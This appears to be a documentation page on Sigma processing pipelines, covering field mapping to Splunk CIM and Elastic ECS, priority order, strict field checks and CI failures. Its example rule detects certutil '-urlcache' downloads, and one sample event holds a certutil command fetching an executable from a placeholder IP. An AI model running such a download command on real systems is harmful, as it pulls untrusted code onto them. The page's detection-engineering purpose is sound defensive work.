---
icon: pipeline
title: Pipelines
description: A pipeline adapts a rule to your data before the backend writes the query.
badges: ["processing pipelines"]
---

A Sigma rule uses generic field names such as `Image` and `CommandLine`. Your SIEM uses its own, such as `process_path` in Splunk's CIM or `process.executable` in Elastic. A [processing pipeline](https://sigmahq.io/docs/digging-deeper/pipelines.html) closes that gap, so the rule can stay the same everywhere.

## What a pipeline changes

A pipeline can rename fields, add conditions and wrap the finished query. This one renames process fields to the CIM names and limits the search to one index.

```sigma live targets="splunk" focus="6-8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: high
```
```yaml pipeline focus="5-9,12-14"
name: Splunk CIM processes
priority: 100
transformations:
  - id: cim_processes
    type: field_name_mapping
    mapping:
      Image: process_path
      CommandLine: process
      ParentImage: parent_process_path
  - id: endpoint_index
    type: add_condition
    conditions:
      index: endpoint
    rule_conditions:
      - type: logsource
        category: process_creation
```

Edit either file and the query follows. Try adding `User: user` to the mapping, then use `User` in the rule.

| Step | Runs on | Examples |
| --- | --- | --- |
| `transformations` | The rule, before the query exists | `field_name_mapping`, `add_condition`, `change_logsource`, `replace_string` |
| `postprocessing` | Each finished query | `simple_template`, `embed`, `replace` |
| `finalizers` | All queries at once | `concat`, `json`, `template` |

Every step can carry conditions, so it runs only for some rules. A condition can test the log source, a field, a tag or any attribute of the rule. [Scope a rule to some hosts](/docs/pipelines/scope) uses this to target domain controllers.

## Order and priority

Pipelines run in order of `priority`, lowest first, and steps within a pipeline run top to bottom. Each step sees the rule as the previous step left it. A condition on `process.executable` therefore only matches after the step that renamed `Image`.

The built-in pipelines for a SIEM usually sit below 100. Give your own pipeline 100 to run after them, or a lower number to change a field before they map it.

## Fail on misnamed fields

Field names are case-sensitive in most SIEMs. The rule below says `Commandline` instead of `CommandLine`, and the query it produces is valid. It simply never matches.

```sigma live targets="splunk" focus="8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    Commandline|contains: '-urlcache'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "real download", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://203.0.113.7/a.exe a.exe"}
]
```

Nothing warns you, and the rule stays silent in production. A pipeline can refuse fields it does not know. `strict_field_mapping_failure` fails the conversion when a field is neither renamed nor already a target name.

```sigma live targets="splunk" focus="8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    Commandline|contains: '-urlcache'
  condition: selection
level: high
```
```yaml pipeline focus="12-13"
name: Splunk CIM fields
priority: 100
transformations:
  - id: cim_processes
    type: field_name_mapping
    mapping:
      Image: process_path
      CommandLine: process
      ParentImage: parent_process_path
      User: user
      ComputerName: dest
  - id: fail_on_unmapped
    type: strict_field_mapping_failure
```

Fix the spelling in `rule.yml` and the query comes back with CIM field names.

## Allow only the fields your index has

A mapping can be correct and still point at a field your data lacks. Elastic's `ecs_windows` pipeline maps `OriginalFileName` to `process.pe.original_file_name`, but an index filled by your own parser may not have that field. An allow-list of the fields in your index catches this.

```sigma live targets="esql@ecs_windows" focus="8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  condition: selection
```
```yaml pipeline focus="5-6,13-16"
name: Fields in our index
priority: 100
transformations:
  - id: only_known_fields
    type: detection_item_failure
    message: This field is not in logs-windows.sysmon_operational
    field_name_cond_op: and
    field_name_conditions:
      - type: include_fields
        mode: re
        fields: ['.+']
      - type: exclude_fields
        mode: re
        fields:
          - '^process\.(executable|command_line|name|parent\.executable)$'
          - '^(host|user)\.name$'
```

`detection_item_failure` fails on every detection item that meets its conditions. Here those are items with a field name (`include_fields '.+'`) that is not on the list (`exclude_fields`). The first condition matters: without it, keyword-only items have no field name and would fail too.

The pipeline runs at priority 100, after `ecs_windows`, so it checks the ECS names rather than the Sigma ones. Delete the `OriginalFileName` line and the rule converts.

> [!TIP] Name the field in the message
> The YAML message is fixed text, so it cannot name the field that failed. Say which index the list guards instead. The [Kusto backend](https://github.com/AttackIQ/pySigma-backend-kusto/blob/main/sigma/pipelines/kusto_common/errors.py) does the same check in Python and includes the field name.

## Fail the build, not the alert

Both checks make `sigma convert` exit with an error, which is what a CI job needs.

```bash
sigma convert -t splunk -p pipelines/splunk_cim.yml rules/
# Error: The following fields are not mapped: Commandline
```

Run it on every pull request and a misspelled field never reaches the SIEM. [Test before you ship](/docs/testing) covers the rest of the checks.

## References

- [SigmaHQ: Processing pipelines](https://sigmahq.io/docs/digging-deeper/pipelines.html)
- [SigmaHQ: Backends](https://sigmahq.io/docs/digging-deeper/backends.html)
- [pySigma: Transformations](https://github.com/SigmaHQ/pySigma/blob/main/sigma/processing/transformations/__init__.py)
- [pySigma: Failure transformations](https://github.com/SigmaHQ/pySigma/blob/main/sigma/processing/transformations/failure.py)
- [Splunk CIM: Endpoint data model](https://docs.splunk.com/Documentation/CIM/latest/User/Endpoint)
- [Elastic Common Schema: Process fields](https://www.elastic.co/docs/reference/ecs/ecs-process)
